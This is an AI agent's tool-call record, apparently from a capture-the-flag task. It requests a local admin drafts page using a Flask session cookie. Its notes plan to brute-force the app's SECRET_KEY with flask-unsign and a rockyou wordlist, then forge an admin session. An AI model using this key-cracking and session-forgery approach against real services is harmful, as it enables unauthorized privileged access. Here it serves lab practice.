# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 保存/admin/drafts响应原文供grep审查；无flag则转rockyou字典爆破","directly_call_identifier":"fetch_admin_drafts_raw","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=.eJwlzkkOwjAMAMC_5MzBTuKl_QxyvAiuLT0h_g4S84J5t3sdeT7a_jquvLX7M9reODqgbS4coLaApApJ0CN0Y2TqYzLMLuCL2As7FmqQZRBNAVubkgaPrpZQ6i4zrObsJqriUmA9nSsJEUAdMXPpQFetdGq_yHXm8d-M9vkCgc8vDA.atXYkQ.FNXsxIxnsc2xuhL1THz0t9RdhDw","https":"auto","keyword":"flag","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/admin/drafts"},"next_movements":[{"content":"用rockyou或更大字典重试flask-unsign SECRET_KEY爆破，命中则伪造_user_id=1的admin会话","id":"rockyou_secret_brute","op":"add"}]}
```

